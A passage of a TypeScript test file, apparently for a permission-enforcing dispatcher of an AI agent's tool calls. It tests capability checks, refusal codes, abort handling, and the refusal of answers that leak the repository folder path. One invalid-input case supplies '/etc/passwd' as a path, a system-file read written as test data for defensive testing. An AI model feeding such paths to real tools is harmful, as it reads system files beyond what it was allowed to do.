import {
  CAPABILITIES,
  type Capability,
  type RepositoryId,
} from "@mymandev/protocol";
import {
  type GrantRecord,
  GrantRecordSchema,
  MUTATING_CAPABILITIES,
} from "@mymandev/permissions";
import { expect, test } from "vitest";
import * as z from "zod";
import type { RunActionCheck } from "../agents/run-executor.ts";
import {
  createPermissionEnforcement,
  type EnforcementRecord,
  type HeldRun,
  type PermissionEnforcement,
} from "../permissions/enforcement.ts";
import type { RepositoryFolderResolution } from "../repository-links/service.ts";
import type { DeviceSessionState } from "../session/session.ts";
import {
  createToolDispatcher,
  createToolRegistry,
  defineTool,
  MAX_TOOL_ANSWER_BYTES,
  MAX_TOOL_INPUT_BYTES,
  type Tool,
  type ToolCallContext,
  type ToolPrepared,
  type ToolRegistry,
  type ToolRunContext,
  type ToolRunFailure,
  type ToolRunOutcome,
  TOOL_CALL_REFUSALS,
} from "./tool-dispatcher.ts";
import {
  DESTINATION_CAPABILITY,
  MAX_RECORDED_COMMAND_BYTES,
  MUTATING_SUBJECT_KINDS,
  type ToolActionRecord,
  type ToolActionSubjectKind,
} from "../permissions/tool-action-record.ts";
import {
  TOOL_CALL_ID_PATTERN,
  TOOL_CALL_RECORD_RESULTS,
  type ToolCallRecord,
  type ToolCallRecordResult,
} from "../permissions/tool-call-record.ts";
import { createReadTools } from "./read-tools.ts";
import {
  MAX_REPOSITORY_PATH_LENGTH,
  MAX_REPOSITORY_PATH_SEGMENT_LENGTH,
} from "./repository-path.ts";

const RUN_ID = "0192f0a0-7b3c-7d4e-8f50-000000000001";
const AGENT_ID = "0192f0a0-7b3c-7d4e-8f50-000000000002";
const DEVICE_ID = "0192f0a0-7b3c-7d4e-8f50-000000000004";
const PROJECT_ID = "0192f0a0-7b3c-7d4e-8f50-000000000006";
const WORKSPACE_ID = "0192f0a0-7b3c-7d4e-8f50-000000000007";
const USER_ID = "0192f0a0-7b3c-7d4e-8f50-000000000008";
const REPOSITORY_ID = "0192f0a0-7b3c-7d4e-8f50-000000000009";
const OTHER_REPOSITORY_ID = "0192f0a0-7b3c-7d4e-8f50-00000000000a";
const PROVIDER_CONNECTION_ID = "0192f0a0-7b3c-7d4e-8f50-00000000000b";
const NOW = Date.parse("2026-11-25T12:00:00.000Z");
/** The ID of every call of `setup`'s dispatcher unless a test makes its own. */
const CALL_ID = "3f1c2d4e-5a6b-4c7d-8e9f-0a1b2c3d4e5f";

const FOLDER = "/home/octocat/secret-web";
const IDENTITY = Object.freeze({ dev: "2049", ino: "131" });

const RUN: HeldRun = Object.freeze({
  runId: RUN_ID,
  agentId: AGENT_ID,
  hostDeviceId: DEVICE_ID,
  repositoryId: REPOSITORY_ID,
  providerConnectionId: PROVIDER_CONNECTION_ID,
}) as HeldRun;

interface Deferred<T> {
  readonly promise: Promise<T>;
  resolve(value: T): void;
  reject(error: unknown): void;
}

function deferred<T>(): Deferred<T> {
  let resolve!: (value: T) => void;
  let reject!: (error: unknown) => void;
  const promise = new Promise<T>((done, fail) => {
    resolve = done;
    reject = fail;
  });
  return { promise, resolve, reject };
}

async function settle(): Promise<void> {
  for (let index = 0; index < 20; index += 1) {
    await Promise.resolve();
  }
}

/** A test tool that notes its runs and answers what the test sets. */
function probeTool(
  name: string,
  capability: Capability = "repo.read",
  answer: (
    input: { value: string },
    context: ToolRunContext,
  ) => Promise<ToolRunOutcome> = async (input) => ({
    ok: true,
    result: { echo: input.value },
  }),
) {
  const runs: { input: { value: string }; context: ToolRunContext }[] = [];
  const tool = defineTool({
    name,
    capability,
    input: z.strictObject({ value: z.string() }),
    // The probe's value is its path, for the record.
    recordPath: (input) => input.value,
    run: (input, context) => {
      runs.push({ input, context });
      return answer(input, context);
    },
  });
  return { tool, runs };
}

/**
 * A fake `RunExecution.check` that notes every request, the call's ID that
 * came beside each, and every end.
 */
function fakeCheck(decide: (request: unknown) => RunActionCheck | unknown) {
  const requests: unknown[] = [];
  const callIds: unknown[] = [];
  let ends = 0;
  const check = (request: unknown, callId?: string): RunActionCheck => {
    requests.push(request);
    callIds.push(callId);
    const decision = decide(request);
    if (
      typeof decision === "object" &&
      decision !== null &&
      (decision as { allowed?: unknown }).allowed === true &&
      !("end" in decision)
    ) {
      return {
        ...(decision as object),
        end: () => {
          ends += 1;
        },
      } as RunActionCheck;
    }
    return decision as RunActionCheck;
  };
  return {
    check,
    requests,
    callIds,
    get ends() {
      return ends;
    },
  };
}

function allowRepo(capability: Capability = "repo.read") {
  return () => ({
    allowed: true,
    request: { agentId: AGENT_ID, capability, repositoryId: REPOSITORY_ID },
  });
}

function setup(
  tools: readonly Tool[],
  options: {
    decide?: (request: unknown) => unknown;
    resolve?: (
      repositoryId: RepositoryId,
    ) => Promise<RepositoryFolderResolution>;
    /**
     * The dispatcher's `realpath`, which reads the real path of the folder;
     * none by default, so that the answer is checked against the folder
     * that the resolution named only.
     */
    realpath?: (folder: string) => Promise<string>;
    /** The recorder's `record`; it takes every record by default. */
    record?: (entry: EnforcementRecord) => unknown;
    now?: () => Date;
    /**
     * A registry other than `createToolRegistry`'s, for a dispatcher that
     * was never held to the registry's rules.
     */
    registry?: ToolRegistry;
    /**
     * The source of the calls' IDs: `CALL_ID` for every call by default, or
     * `"dispatcher"` for the dispatcher's own, `crypto.randomUUID`.
     */
    newCallId?: (() => string) | "dispatcher";
  } = {},
) {
  const newCallId = options.newCallId ?? (() => CALL_ID);
  const resolutions: RepositoryId[] = [];
  const records: EnforcementRecord[] = [];
  const dispatcher = createToolDispatcher({
    registry: options.registry ?? createToolRegistry(tools),
    resolveFolder: async (repositoryId) => {
      resolutions.push(repositoryId);
      return options.resolve === undefined
        ? { ok: true, repositoryId, folder: FOLDER, identity: IDENTITY }
        : options.resolve(repositoryId);
    },
    ...(options.realpath === undefined ? {} : { realpath: options.realpath }),
    recorder: {
      record: (entry) => {
        records.push(entry);
        return (
          options.record === undefined ? undefined : options.record(entry)
        ) as undefined;
      },
    },
    now: options.now ?? (() => new Date(NOW)),
    ...(newCallId === "dispatcher" ? {} : { newCallId }),
  });
  const checker = fakeCheck(options.decide ?? allowRepo());
  const controller = new AbortController();
  const context: ToolCallContext = {
    run: RUN,
    check: checker.check,
    signal: controller.signal,
  };
  return { dispatcher, checker, controller, context, resolutions, records };
}

/** The record of an allowed call of the probe, with `fields` changed. */
function callRecord(fields: Partial<ToolCallRecord> = {}): ToolCallRecord {
  return {
    kind: "tool_call_allowed",
    callId: CALL_ID,
    tool: "probe",
    capability: "repo.read",
    path: "x",
    result: "ok",
    runId: RUN_ID,
    agentId: AGENT_ID,
    repositoryId: REPOSITORY_ID,
    providerConnectionId: PROVIDER_CONNECTION_ID,
    at: new Date(NOW).toISOString(),
    ...fields,
  } as ToolCallRecord;
}

test("the refusal codes are a closed list", () => {
  expect(TOOL_CALL_REFUSALS).toEqual([
    "unknown_tool",
    "aborted",
    "denied",
    "invalid_input",
    "repository_unavailable",
    "path_refused",
    "path_denied",
    "not_found",
    "not_a_file",
    "not_a_directory",
    "not_empty",
    "exists",
    "read_failed",
    "write_failed",
    "content_too_large",
    "text_not_found",
    "text_not_unique",
    "git_failed",
    "shell_failed",
    "answer_too_large",
    "answer_has_path",
    "tool_failed",
    "record_failed",
  ]);
  expect(Object.isFrozen(TOOL_CALL_REFUSALS)).toBe(true);
  // A recorded result is `ok` or a refusal after the check; never one that
  // comes before or at it, nor the record's own failure.
  expect(TOOL_CALL_RECORD_RESULTS).toEqual([
    "ok",
    ...TOOL_CALL_REFUSALS.filter(
      (code) =>
        code !== "unknown_tool" &&
        code !== "denied" &&
        code !== "record_failed",
    ),
    // The one result that is no answer's code: the call was refused with
    // `record_failed` because the record of its action was refused.
    "record_refused",
  ]);
  expect(Object.isFrozen(TOOL_CALL_RECORD_RESULTS)).toBe(true);
});

test("an allowed call checks exactly the tool's capability for the run's agent and repository, then resolves the folder and runs the tool, and ends the held action", async () => {
  const probe = probeTool("probe");
  const harness = setup([probe.tool]);
  const answer = await harness.dispatcher.call(harness.context, "probe", {
    value: "hello",
  });
  expect(answer).toEqual({
    ok: true,
    tool: "probe",
    result: { echo: "hello" },
  });
  expect(harness.checker.requests).toEqual([
    { agentId: AGENT_ID, capability: "repo.read", repositoryId: REPOSITORY_ID },
  ]);
  // The call's ID comes beside the request, never in it.
  expect(harness.checker.callIds).toEqual([CALL_ID]);
  expect(harness.resolutions).toEqual([REPOSITORY_ID]);
  expect(probe.runs).toHaveLength(1);
  expect(probe.runs[0]?.context.folder).toBe(FOLDER);
  expect(probe.runs[0]?.context.folderIdentity).toEqual(IDENTITY);
  expect(probe.runs[0]?.context.signal).toBe(harness.controller.signal);
  await settle();
  expect(harness.checker.ends).toBe(1);
});

test("every call is checked again: nothing is cached between calls", async () => {
  const probe = probeTool("probe");
  let allow = true;
  const harness = setup([probe.tool], {
    decide: () =>
      allow ? allowRepo()() : { allowed: false, reason: "no_grant" },
  });
  expect(
    (await harness.dispatcher.call(harness.context, "probe", { value: "a" }))
      .ok,
  ).toBe(true);
  allow = false;
  expect(
    await harness.dispatcher.call(harness.context, "probe", { value: "a" }),
  ).toEqual({ ok: false, code: "denied", reason: "no_grant" });
  expect(harness.checker.requests).toHaveLength(2);
  expect(probe.runs).toHaveLength(1);
});

test("a denial runs nothing and resolves no folder, whatever the reason", async () => {
  for (const reason of [
    "no_grant",
    "signed_out",
    "store_unusable",
    "no_scope",
  ]) {
    const probe = probeTool("probe");
    const harness = setup([probe.tool], {
      decide: () => ({ allowed: false, reason }),
    });
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
    ).toEqual({ ok: false, code: "denied", reason });
    expect(probe.runs).toEqual([]);
    expect(harness.resolutions).toEqual([]);
  }
});

test("a check that throws or answers no decision denies with check_failed and runs nothing", async () => {
  for (const decide of [
    () => {
      throw new Error("check failed");
    },
    () => undefined,
    () => null,
    () => "allowed",
    () => ({ allowed: "yes" }),
    () => ({}),
  ]) {
    const probe = probeTool("probe");
    const harness = setup([probe.tool], { decide });
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
    ).toEqual({ ok: false, code: "denied", reason: "check_failed" });
    expect(probe.runs).toEqual([]);
    expect(harness.resolutions).toEqual([]);
  }
});

test("an allowed decision for another capability or another repository is not acted on", async () => {
  for (const request of [
    {
      agentId: AGENT_ID,
      capability: "repo.write",
      repositoryId: REPOSITORY_ID,
    },
    {
      agentId: AGENT_ID,
      capability: "repo.read",
      repositoryId: OTHER_REPOSITORY_ID,
    },
    {
      agentId: AGENT_ID,
      capability: "provider.use",
      providerConnectionId: PROVIDER_CONNECTION_ID,
    },
  ]) {
    const probe = probeTool("probe");
    const harness = setup([probe.tool], {
      decide: () => ({ allowed: true, request }),
    });
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
    ).toEqual({ ok: false, code: "denied", reason: "check_failed" });
    expect(probe.runs).toEqual([]);
    expect(harness.resolutions).toEqual([]);
    expect(harness.checker.ends).toBe(1);
  }
});

test("an unknown tool is refused before any check, also a name of the object prototype", async () => {
  const probe = probeTool("probe");
  const harness = setup([probe.tool]);
  for (const name of [
    "Probe",
    "probe ",
    "read_file",
    "__proto__",
    "constructor",
    "toString",
    "hasOwnProperty",
    "",
    7,
    null,
    undefined,
    { name: "probe" },
    ["probe"],
  ]) {
    expect(
      await harness.dispatcher.call(harness.context, name, { value: "x" }),
      String(name),
    ).toEqual({ ok: false, code: "unknown_tool" });
  }
  expect(harness.checker.requests).toEqual([]);
  expect(probe.runs).toEqual([]);
});

test("an invalid input is refused with invalid_input after the check, runs nothing, and ends the held action", async () => {
  const probe = probeTool("probe");
  const harness = setup([probe.tool]);
  const inputs: unknown[] = [
    undefined,
    null,
    "x",
    [],
    {},
    { value: 7 },
    { value: "x", extra: true },
    { value: "x", path: "/etc/passwd" },
    Object.create({ value: "inherited" }) as unknown,
    { value: "x".repeat(MAX_TOOL_INPUT_BYTES) },
    { value: 1n },
  ];
  for (const input of inputs) {
    expect(
      await harness.dispatcher.call(harness.context, "probe", input),
      String(input),
    ).toEqual({ ok: false, code: "invalid_input" });
  }
  expect(probe.runs).toEqual([]);
  expect(harness.resolutions).toEqual([]);
  expect(harness.checker.requests).toHaveLength(inputs.length);
  expect(harness.checker.ends).toBe(inputs.length);
});

test("an input whose getter throws is invalid, never a failure of the call", async () => {
  const probe = probeTool("probe");
  const harness = setup([probe.tool]);
  const input = {
    get value(): string {
      throw new Error("getter");
    },
  };
  expect(
    await harness.dispatcher.call(harness.context, "probe", input),
  ).toEqual({
    ok: false,
    code: "invalid_input",
  });
  expect(probe.runs).toEqual([]);
});

test("a repository that does not resolve runs nothing, with the resolution's reason", async () => {
  for (const reason of [
    "not_linked",
    "nested_link",
    "changed_folder",
  ] as const) {
    const probe = probeTool("probe");
    const harness = setup([probe.tool], {
      resolve: async () => ({ ok: false, reason }),
    });
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
    ).toEqual({ ok: false, code: "repository_unavailable", reason });
    expect(probe.runs).toEqual([]);
    expect(harness.checker.ends).toBe(1);
  }
  const probe = probeTool("probe");
  const harness = setup([probe.tool], {
    resolve: () => Promise.reject(new Error(FOLDER)),
  });
  expect(
    await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
  ).toEqual({
    ok: false,
    code: "repository_unavailable",
    reason: "unavailable",
  });
  expect(probe.runs).toEqual([]);
});

test("an aborted run checks nothing and runs nothing", async () => {
  const probe = probeTool("probe");
  const harness = setup([probe.tool]);
  harness.controller.abort();
  expect(
    await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
  ).toEqual({ ok: false, code: "aborted" });
  expect(harness.checker.requests).toEqual([]);
  expect(probe.runs).toEqual([]);
});

test("an abort while the folder resolves runs nothing and ends the held action", async () => {
  const probe = probeTool("probe");
  const resolution = deferred<RepositoryFolderResolution>();
  const harness = setup([probe.tool], { resolve: () => resolution.promise });
  const answer = harness.dispatcher.call(harness.context, "probe", {
    value: "x",
  });
  await settle();
  harness.controller.abort();
  resolution.resolve({
    ok: true,
    repositoryId: REPOSITORY_ID as RepositoryId,
    folder: FOLDER,
    identity: IDENTITY,
  });
  expect(await answer).toEqual({ ok: false, code: "aborted" });
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);
});

test("an abort while the folder resolution hangs answers aborted at once and ends the held action; a late resolution runs nothing", async () => {
  for (const settleLate of [
    (resolution: Deferred<RepositoryFolderResolution>) =>
      resolution.resolve({
        ok: true,
        repositoryId: REPOSITORY_ID as RepositoryId,
        folder: FOLDER,
        identity: IDENTITY,
      }),
    (resolution: Deferred<RepositoryFolderResolution>) =>
      resolution.reject(new Error(FOLDER)),
  ]) {
    const probe = probeTool("probe");
    const resolution = deferred<RepositoryFolderResolution>();
    const harness = setup([probe.tool], { resolve: () => resolution.promise });
    let answered: unknown = "pending";
    void harness.dispatcher
      .call(harness.context, "probe", { value: "x" })
      .then((answer) => {
        answered = answer;
      });
    await settle();
    expect(harness.resolutions).toEqual([REPOSITORY_ID]);
    expect(answered).toBe("pending");
    // The resolution never settles before the abort is answered.
    harness.controller.abort();
    await settle();
    expect(answered).toEqual({ ok: false, code: "aborted" });
    expect(harness.checker.ends).toBe(1);
    settleLate(resolution);
    await settle();
    expect(probe.runs).toEqual([]);
    expect(harness.checker.ends).toBe(1);
  }
});

test("an abort while the tool runs answers aborted at once; the held action ends only when the tool settled, and its late answer is dropped", async () => {
  const work = deferred<ToolRunOutcome>();
  const probe = probeTool("probe", "repo.read", () => work.promise);
  const harness = setup([probe.tool]);
  const answer = harness.dispatcher.call(harness.context, "probe", {
    value: "x",
  });
  await settle();
  expect(probe.runs).toHaveLength(1);
  harness.controller.abort();
  expect(await answer).toEqual({ ok: false, code: "aborted" });
  expect(harness.checker.ends).toBe(0);
  work.resolve({ ok: true, result: { late: true } });
  await settle();
  expect(harness.checker.ends).toBe(1);
});

test("a tool that settles after an abort with a rejection leaves nothing unhandled", async () => {
  const work = deferred<ToolRunOutcome>();
  const probe = probeTool("probe", "repo.read", () => work.promise);
  const harness = setup([probe.tool]);
  const answer = harness.dispatcher.call(harness.context, "probe", {
    value: "x",
  });
  await settle();
  harness.controller.abort();
  expect(await answer).toEqual({ ok: false, code: "aborted" });
  work.reject(new Error(FOLDER));
  await settle();
  expect(harness.checker.ends).toBe(1);
});

test("a tool that throws, rejects, or answers something else fails with tool_failed and never shows its error", async () => {
  const answers: (() => Promise<ToolRunOutcome>)[] = [
    () => {
      throw new Error(FOLDER);
    },
    () => Promise.reject(new Error(FOLDER)),
    () => Promise.resolve(undefined as unknown as ToolRunOutcome),
    () =>
      Promise.resolve({
        ok: false,
        code: "denied",
      } as unknown as ToolRunOutcome),
    () =>
      Promise.resolve({
        ok: false,
        code: "made_up",
      } as unknown as ToolRunOutcome),
    () => Promise.resolve({ ok: true, result: { big: 1n } }),
    () => Promise.resolve({ ok: true, result: undefined }),
  ];
  for (const run of answers) {
    const probe = probeTool("probe", "repo.read", run);
    const harness = setup([probe.tool]);
    const answer = await harness.dispatcher.call(harness.context, "probe", {
      value: "x",
    });
    expect(answer).toEqual({ ok: false, code: "tool_failed" });
    await settle();
    expect(harness.checker.ends).toBe(1);
  }
});

test("a tool's own refusal passes with its reason", async () => {
  const probe = probeTool("probe", "repo.read", async () => ({
    ok: false,
    code: "path_refused",
    reason: "outside",
  }));
  const harness = setup([probe.tool]);
  expect(
    await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
  ).toEqual({ ok: false, code: "path_refused", reason: "outside" });
});

test("an answer larger than the bound is refused; one at the bound passes", async () => {
  // `{"s":"..."}` is 8 bytes around the text.
  const atBound = "a".repeat(MAX_TOOL_ANSWER_BYTES - 8);
  for (const [text, ok] of [
    [atBound, true],
    [`${atBound}a`, false],
    // Two bytes in UTF-8 for each character.
    ["\u00e9".repeat(MAX_TOOL_ANSWER_BYTES / 2), false],
  ] as const) {
    const probe = probeTool("probe", "repo.read", async () => ({
      ok: true,
      result: { s: text },
    }));
    const harness = setup([probe.tool]);
    const answer = await harness.dispatcher.call(harness.context, "probe", {
      value: "x",
    });
    expect(answer.ok).toBe(ok);
    if (!ok) {
      expect(answer).toEqual({ ok: false, code: "answer_too_large" });
    }
  }
});

test("an answer that holds the repository's folder is refused, in any case and with either separator", async () => {
  for (const leaked of [
    FOLDER,
    `${FOLDER}/src/index.ts`,
    FOLDER.toUpperCase(),
    FOLDER.replaceAll("/", "\\"),
    `see ${FOLDER} here`,
  ]) {
    const probe = probeTool("probe", "repo.read", async () => ({
      ok: true,
      result: { nested: { list: [leaked] } },
    }));
    const harness = setup([probe.tool]);
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
      leaked,
    ).toEqual({ ok: false, code: "answer_has_path" });
  }
  // A Windows folder, written with backslashes.
  const windowsFolder = "C:\\Users\\octocat\\secret-web";
  for (const leaked of [windowsFolder, "c:/users/octocat/secret-web/a.ts"]) {
    const probe = probeTool("probe", "repo.read", async () => ({
      ok: true,
      result: { path: leaked },
    }));
    const harness = setup([probe.tool], {
      resolve: async (repositoryId) => ({
        ok: true,
        repositoryId,
        folder: windowsFolder,
        identity: IDENTITY,
      }),
    });
    expect(
      await harness.dispatcher.call(harness.context, "probe", { value: "x" }),
      leaked,
    ).toEqual({ ok: false, code: "answer_has_path" });
  }
});

/** A folder of Windows, as the resolution names it. */
const WINDOWS_FOLDER = "C:\\Users\\octocat\\secret-web";

/** The answer that refuses an answer that holds the folder. */
const HAS_PATH = Object.freeze({ ok: false, code: "answer_has_path" });

/** A resolution of the run's repository to `folder`. */
function resolvingTo(folder: string) {
  return async (
    repositoryId: RepositoryId,
  ): Promise<RepositoryFolderResolution> => ({
    ok: true,
    repositoryId,
    folder,
    identity: IDENTITY,
  });
}

/** What a call answers whose tool answers `result`, on a harness of its own. */
async function answerFor(
  result: unknown,
  options: Parameters<typeof setup>[1] = {},
) {
  const probe = probeTool("probe", "repo.read", async () => ({
    ok: true,
    result,
  }));
  const harness = setup([probe.tool], options);
  return harness.dispatcher.call(harness.context, "probe", { value: "x" });
}

test("an answer that holds the folder with any run of separators between its names is refused: doubled backslashes, escaped ones in a JSON text, and mixed or doubled slashes, wherever the folder stands", async () => {
  // What a JSON file writes for a Windows path, as ESLint's cache or a
  // coverage file holds it: every backslash doubled in the file, and four
  // of them in the answer's own JSON text.
  const doubled = WINDOWS_FOLDER.replaceAll("\\", "\\\\");
  const cache = JSON.stringify({
    [`${WINDOWS_FOLDER}\\src\\a.ts`]: { size: 20 },
  });
  expect(cache).toContain(doubled);
  expect(JSON.stringify({ content: cache })).toContain(
    WINDOWS_FOLDER.replaceAll("\\", "\\\\\\\\"),
  );
  const windows = { resolve: resolvingTo(WINDOWS_FOLDER) };
  for (const content of [
    doubled,
    cache,
    // A JSON text written into a JSON text: four backslashes in the file.
    JSON.stringify(JSON.stringify({ root: WINDOWS_FOLDER })),
    "C:/Users\\octocat/secret-web",
    "C:\\\\/Users//octocat\\\\\\secret-web",
    "file:///c:/users/octocat/secret-web/src/a.ts",
    "\\\\?\\C:\\Users\\octocat\\secret-web",
    doubled.toUpperCase(),
    // Where the folder stands: after a name, before a quote, a comma, a
    // bracket, a line break (also after a separator of its own), or a tab,
    // and as the value of a JSON text.
    `root=${doubled}`,
    `"${doubled}"`,
    `${doubled},next`,
    `[${doubled}]`,
    `${doubled}\nnext`,
    `${doubled}\\\nnext`,
    `${doubled}\tnext`,
    `{"root":"${doubled}\\\\"}`,
  ]) {
    expect(
      await answerFor({ path: "cache.json", content }, windows),
      content,
    ).toEqual(HAS_PATH);
  }
  // A key of the answer is part of its text as well.
  expect(await answerFor({ [doubled]: true }, windows)).toEqual(HAS_PATH);
  // A folder of POSIX form, with doubled, escaped, and mixed separators.
  for (const content of [
    "//home//octocat//secret-web",
    "\\home\\octocat/secret-web",
    "\\\\home\\\\octocat\\\\secret-web",
    // `\/`, as some programs escape a slash in the JSON that they write.
    JSON.stringify({ [`${FOLDER}/src/a.ts`]: 1 }).replaceAll("/", "\\/"),
    `${FOLDER.toUpperCase()}//SRC`,
  ]) {
    expect(await answerFor({ content }), content).toEqual(HAS_PATH);
  }
});

test("an answer that only comes near the folder is answered: a part of it, another parent, a separator taken out, or the escape of another character where a separator would stand", async () => {
  for (const content of [
    "/home/octocat/secret-we",
    "/home/octocat/secret",
    "/home/octocat2/secret-web",
    "/home/octocat/other/secret-web",
    "home/octocat/secret-web",
    "/home/octocat-secret-web",
    "/home/octocat/secret_web",
  ]) {
    expect(await answerFor({ content }), content).toMatchObject({ ok: true });
  }
  for (const content of [
    "C:\\Users\\octocat\\secret-we",
    "D:\\Users\\octocat\\secret-web",
    "C:Users\\octocat\\secret-web",
    "C:\\\\Users\\\\octocat2\\\\secret-web",
  ]) {
    expect(
      await answerFor({ content }, { resolve: resolvingTo(WINDOWS_FOLDER) }),
      content,
    ).toMatchObject({ ok: true });
  }
  // JSON writes a line break, a tab, a quote, and a control character with
  // a backslash of its own, which is no separator of the data: the folder
  // `/srv/name` is not in `/srv`, a line break, and `ame`, although that
  // text's JSON is `/srv\name`. With a backslash of the data in the same
  // place, each is the folder and is refused.
  for (const [folder, nearMiss, hit] of [
    ["/srv/name", "/srv\name", "/srv\\name"],
    ["/srv/tabs", "/srv\tabs", "/srv\\tabs"],
    ["/srv/rows", "/srv\rows", "/srv\\rows"],
    ["/srv/back", "/srv\back", "/srv\\back"],
    ["/srv/feed", "/srv\feed", "/srv\\feed"],
    ['/srv/"quoted', '/srv"quoted', '/srv\\"quoted'],
    ["/srv/u0001", "/srv\u0001", "/srv\\u0001"],
  ] as const) {
    const options = { resolve: resolvingTo(folder) };
    expect(
      await answerFor({ content: nearMiss }, options),
      folder,
    ).toMatchObject({ ok: true });
    expect(await answerFor({ content: hit }, options), folder).toEqual(
      HAS_PATH,
    );
  }
});

test("the check has no boundary after the folder, as before: a sibling whose name begins with the folder's own is refused as well", async () => {
  // The folder's whole text stands in `secret-web-old` and `secret-web2`,
  // and the check is a search for that text, as it has always been. Letting
  // such a sibling pass would take a boundary after the folder, which this
  // check does not have.
  for (const content of [
    `${FOLDER}-old/src/a.ts`,
    `${FOLDER}2`,
    `${FOLDER}.bak`,
  ]) {
    expect(await answerFor({ content }), content).toEqual(HAS_PATH);
  }
  expect(
    await answerFor(
      { content: `${WINDOWS_FOLDER}-old\\a.ts`.replaceAll("\\", "\\\\") },
      { resolve: resolvingTo(WINDOWS_FOLDER) },
    ),
  ).toEqual(HAS_PATH);
});

test("an answer that holds the folder with a Greek capital sigma at the end of a name is refused where the folder has `σ`, and the other way round, which lower case alone keeps apart", async () => {
  // Lower case writes a capital sigma at the end of a word as `ς` and
  // anywhere else as `σ`, while NTFS opens `ΟΔΥΣ` and `οδυσ` as one folder.
  const lower = "C:\\Users\\\u03bf\u03b4\u03c5\u03c3\\repo";
  const upper = "C:\\Users\\\u039f\u0394\u03a5\u03a3\\repo";
  for (const [folder, content] of [
    [lower, upper],
    [upper, lower],
  ] as const) {
    expect(
      await answerFor({ content }, { resolve: resolvingTo(folder) }),
      content,
    ).toEqual(HAS_PATH);
  }
});

test("an answer that holds the folder with the Kelvin sign for its `k` is refused, which upper case alone keeps apart", async () => {
  // Lower case writes the Kelvin sign (U+212A) as `k`, while upper case
  // keeps it as it is: the lower case before the upper keeps this refused.
  expect(
    await answerFor(
      { content: "/srv/\u212ait/src" },
      { resolve: resolvingTo("/srv/kit") },
    ),
  ).toEqual(HAS_PATH);
});

test("the answer is a plain JSON copy of the tool's result", async () => {
  const result = { list: [1, "two", { three: null }], when: new Date(NOW) };
  const probe = probeTool("probe", "repo.read", async () => ({
    ok: true,
    result,
  }));
  const harness = setup([probe.tool]);
  const answer = await harness.dispatcher.call(harness.context, "probe", {
    value: "x",
  });
  expect(answer).toEqual({
    ok: true,
    tool: "probe",
    result: {
      list: [1, "two", { three: null }],
      when: new Date(NOW).toISOString(),
    },
  });
  expect(answer.ok && answer.result).not.toBe(result);
  expect(Object.isFrozen(answer)).toBe(true);
});

test("the registry refuses a malformed name, a name given twice, and a capability that is not scoped to a repository", () => {
  for (const name of [
    "",
    "Read",
    "read-file",
    "read.file",
    "1read",
    "a".repeat(65),
  ]) {
    expect(() => createToolRegistry([probeTool(name).tool]), name).toThrow(
      "TOOL_NAME_PATTERN",
    );
  }
  expect(() =>
    createToolRegistry([probeTool("probe").tool, probeTool("probe").tool]),
  ).toThrow("same name");
  for (const capability of ["provider.use", "repo.admin", "toString"]) {
    expect(
      () =>
        createToolRegistry([probeTool("probe", capability as Capability).tool]),
      capability,
    ).toThrow("not scoped to a repository");
  }
  const registry = createToolRegistry([
    probeTool("probe").tool,
    actionProbe("other", "path").tool,
  ]);
  expect(registry.names()).toEqual(["probe", "other"]);
  expect(Object.isFrozen(registry)).toBe(true);
});

test("the registry refuses a tool of a mutating capability that declares no subject: a write or a shell tool cannot be added without a record before its action", () => {
  for (const capability of [
    "repo.write",
    "git.commit",
    "git.push",
    "terminal.execute",
  ] as const) {
    expect(
      () => createToolRegistry([probeTool("probe", capability).tool]),
      capability,
    ).toThrow("declares no subject");
    expect(MUTATING_CAPABILITIES.has(capability), capability).toBe(true);
  }
  // The rule is of the mutating capabilities only: a read tool declares no
  // subject and is held.
  expect(MUTATING_CAPABILITIES.has("repo.read")).toBe(false);
  expect(createToolRegistry([probeTool("probe").tool]).names()).toEqual([
    "probe",
  ]);
});

test("the registry refuses a subject whose kind does not fit the capability: a shell names a command, and a write, a commit, and a push a path", () => {
  const unfit = [
    ["repo.write", "command"],
    ["git.commit", "command"],
    ["git.push", "command"],
    ["terminal.execute", "path"],
  ] as const;
  for (const [capability, kind] of unfit) {
    expect(
      () =>
        createToolRegistry([actionProbe("probe", kind, { capability }).tool]),
      `${capability} ${kind}`,
    ).toThrow("does not fit its capability");
  }
  for (const [capability, kind] of [
    ["repo.write", "path"],
    ["git.commit", "path"],
    ["terminal.execute", "command"],
  ] as const) {
    expect(
      createToolRegistry([
        actionProbe("probe", kind, { capability }).tool,
      ]).names(),
      `${capability} ${kind}`,
    ).toEqual(["probe"]);
  }
  // A push names a path as well, and prepares its action besides, so that
  // its record holds its destination (below).
  expect(createToolRegistry([preparedProbe("probe").tool]).names()).toEqual([
    "probe",
  ]);
  // A commit and a push name a path: the part of the working tree that the
  // action covers.
  expect(MUTATING_SUBJECT_KINDS).toEqual({
    "repo.write": "path",
    "git.commit": "path",
    "git.push": "path",
    "terminal.execute": "command",
  });
  expect(Object.keys(MUTATING_SUBJECT_KINDS).sort()).toEqual(
    [...MUTATING_CAPABILITIES].sort(),
  );
});

test("the dispatcher holds the same rule on every call: a registry built by hand cannot put a write through without a fitting subject, and nothing runs and nothing is recorded", async () => {
  // `ToolRegistry` is an interface, so a bare object satisfies it: a test
  // harness promoted to production, or a second dispatcher, can hold a tool
  // that `createToolRegistry` would have refused.
  const cases = [
    {
      label: "no subject at all",
      probe: probeTool("write_probe", "repo.write"),
    },
    {
      label: "a command subject for a write",
      probe: actionProbe("write_probe", "command", {
        capability: "repo.write",
      }),
    },
    {
      label: "a path subject for a shell",
      probe: actionProbe("shell_probe", "path", {
        capability: "terminal.execute",
      }),
    },
  ];
  for (const { label, probe } of cases) {
    const name = probe.tool.name;
    const registry: ToolRegistry = Object.freeze({
      get: (asked: unknown) => (asked === name ? probe.tool : null),
      names: () => [name],
    });
    const harness = setup([], {
      registry,
      decide: allowRepo(probe.tool.capability),
    });
    const answer = await harness.dispatcher.call(harness.context, name, {
      value: "src/a.ts",
    });
    expect(answer, label).toEqual({ ok: false, code: "tool_failed" });
    // Nothing ran at all: the capability was never checked, no folder was
    // resolved, the tool did not run, and no line was written, not even the
    // `tool_call_allowed` line of an allowed call.
